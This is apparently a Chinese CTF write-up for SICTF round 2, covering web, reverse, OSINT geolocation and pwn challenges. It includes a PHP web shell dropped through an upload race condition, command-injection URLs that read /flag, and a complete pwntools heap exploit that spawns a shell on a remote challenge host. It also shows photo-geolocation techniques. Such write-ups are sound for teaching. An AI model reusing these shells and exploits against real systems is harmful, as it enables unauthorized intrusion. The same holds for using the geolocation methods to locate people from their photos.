---
title: SICTFround2 wp
date: 2023-02-06
summary: CTF 比赛题目的解题思路与复现记录。
category: CTF 复现
tags:
- WP
---


# WEB

## 签到include
![](/img/SICTF/1.jpg)
首先进入发现有SICTF传参，并且限制了前三个字符为php
加上这里有include（）可推断为文件包含漏洞
利用php伪协议

![](/img/SICTF/2.png)
得到密文
PD9waHAKJGZpbGVfcGF0aCA9ICIvZmxhZyI7CmlmIChmaWxlX2V4aXN0cygkZmlsZV9wYXRoKSkgewogICAgJGZsYWcgPSBmaWxlX2dldF9jb250ZW50cygkZmlsZV9wYXRoKTsKfQplbHNlewogICAgZWNobyAiZXJyb3IiOwp9Cg==


base64解密
```php
<?php
$file_path = "/flag";
if (file_exists($file_path)) {
    $flag = file_get_contents($file_path);
}
else{
    echo "error";
?>
```

可见直接读flag目录即可得到flag
![](/img/SICTF/4.png)
解码得到
SICTF{ed2cb4ee-506f-47a8-821e-eb222183bad6}


## PHP_baby
进来先看源代码
![](/img/SICTF/5.png)
发现对key做了限制
参考文章：https://blog.csdn.net/mochu7777777/article/details/115050295
绕过
![](/img/SICTF/6.png)


然后这里一眼无参数rce
参考：https://zhuanlan.zhihu.com/p/157431794

![](/img/SICTF/7.png)


## BABY_PHP
![](/img/SICTF/8.png)

看到对，和（做了限制
![](/img/SICTF/9.png)

绕过
然后试着读flag
![](/img/SICTF/10.png)

发现为空，所以决定看页面源代码
![](/img/SICTF/11.png)

所以这个和include那道题一样直接cat /flag就行

![](/img/SICTF/12.png)
拿到flag

## 你能跟得上我的speed吗、

进来首先随便上传一个文件
![](/img/SICTF/13.png)

发现被秒删 然后思路就是条件竞争
上传4.php
```php
<?php
file_put_contents("1.php",'<?php eval($_GET["123"]);?>');
	echo "success";
?>
```
burp一直发包然后写一个python'一直读这个文件

```python
import requests
while 1:
    requests.get("http://210.44.151.51:10441/uploads/4.php")
    print("test")
```

![](/img/SICTF/14.png)
playload：http://210.44.151.51:10441/uploads/1.php?123=phpinfo();


http://210.44.151.51:10441/uploads/1.php?123=echo%20`cat%20/flag;
![](/img/SICTF/15.png)


---


#  RE

拿到一个文件
![](/img/SICTF/16.png)

直接txt查看
![](/img/SICTF/17.png)

get flag

## virus
因为主办方不查wp，所以那边只要求交部分图片
so，没有写wp
![](/img/SICTF/18.png)
![](/img/SICTF/19.png)
![](/img/SICTF/caa448dc0beb40b4a5d2b4246e52ffb.png)
![](/img/SICTF/caf8b84ebbc7460a98fe08e28f3f588.png)

![](/img/SICTF/81578a716ab7767211ad77feb6c9531.png)

---
# 社工

## 购物之旅

看见活动
![](/img/SICTF/20.png)

查找
![](/img/SICTF/64d2a8d114865207166b1ebf3cf1b9c.jpg)
发现在顺义金街

然后再看到BHG直接查询

找到地址
北京市顺义区新顺南大街北京华联顺义金街购物中心

## 天桥

根据图片判断
1旁边为公交车2公家车专用车道城市有北京，天津，贵阳，郑州，大连，杭州，海口，南京，武汉，乌鲁木齐，厦门，西安，沈阳，银川，民和，上海，深圳3中间护栏为金色4护栏底座有平行花纹，柱头为金字塔形状，侧面大孩子有个圆形或人形图案5在网上查找照片仔细对比，符合上述条件为西安市政护栏5从西安寻找并仔细对比6从图片看出道路两旁树叶形状推断树大概为梧桐树7从上述条件查找得出答案

群里有人说是余出的题看qq空间判断是陕西

然后在地图上对比得出答案

陕西省西安市碑林区友谊西路



## 美丽的月光
4.89 QkP:/ 复制打开抖音，看看# 网络迷踪 # 推理 # 冯柯南 网络迷踪：推理中环环相扣的逻辑 遗憾这是一次几乎失败的挑战 # ... https://v.douyin.com/ieAjDv3B/

重庆市合川区秋季
## 宝塔镇河妖
百度识图
![](/img/SICTF/ff201efa1aae0f72b55ad43e457f4e9.jpg)

直接找地点宝相寺

山东省济宁市汶上县


## 美女姐姐
百度识图
![](/img/SICTF/a340c27e5d08f9f93fb77072e02fdc6.jpg)


定位直接看
![](/img/SICTF/94b36b7d9d6b5d6441b81678714b111.png)

然后周围的公园
福建省福州市仓山区烟台山公园

---
# pwn 

## 签到

打开判断为下溢

直接nc ip port

买2**32-1000个 直接买flag
![](/img/SICTF/50ed5762238d9b60e91d0ce8b7d93e1.jpg)

![](/img/SICTF/b85c231b43fbc0706c651244cfe193b.jpg)

## BABY_HEAP

IDA启动
![](/img/SICTF/5b31ea98d29eb2026e33c7016ce095f.png)

先申请16个堆块控制chunk_size作为伪块头

0x100刚好溢出 能够在里面写0
然后house of orange手法拿到一块unsorted bin里的块
之后执行unsorted bin，拿下之前在块表里的伪块
unsorted bin attack*
之后利用got表拆出malloc地址 泄露libc 最后把malloc搞到one gadget上就能getshell

```python
from pwn import *

context.terminal = ['konsole', '-e']
context.log_level = 'debug'

#p = process("./baby_heap")
p = remote("210.44.151.51", 10069)
elf = ELF("./baby_heap")

def add(size, content):
    p.recvuntil(">\n")
    p.sendline("1")
    p.recvuntil(":\n")
    p.sendline(str(size))
    p.recvuntil(":\n")
    p.sendline(content)

def edit(idx, size, content):
    p.recvuntil(">\n")
    p.sendline("2")
    p.recvuntil(":\n")
    p.sendline(str(idx))
    p.recvuntil(":\n")
    p.sendline(str(size))
    p.recvuntil(":\n")
    p.sendline(content)

def show(idx):
    p.recvuntil(">\n")
    p.sendline("3")
    p.recvuntil(":\n")
    p.sendline(str(idx))
    return u64(p.recv(8))


# Construct chunk_size
for i in range(16):
    add(0x100, "owo")
add(0x110, "awa")
add(0x1, "q")

edit(17, 0x30, b'a' * 0x18 + p64(0xdc1))
add(0x1000, "qwq")

edit(17, 0x40, b'a' * 0x18 + p64(0x111) + p64(114514) + p64(0x4040c8))
add(0x100, "nya")
add(0x100, "owo")

edit(20, 0x10, p64(0) + p64(elf.got['malloc']))
malloc_addr = show(0)
log.success("malloc_addr = " + hex(malloc_addr))
libc_base = malloc_addr - 0x84180
one_gadget_addr = 0xf1247 + libc_base
edit(0, 0x8, p64(one_gadget_addr))

#gdb.attach(p)
p.recvuntil(">\n")
p.sendline("1")
p.recvuntil(":\n")
p.sendline("233")

p.interactive()


```
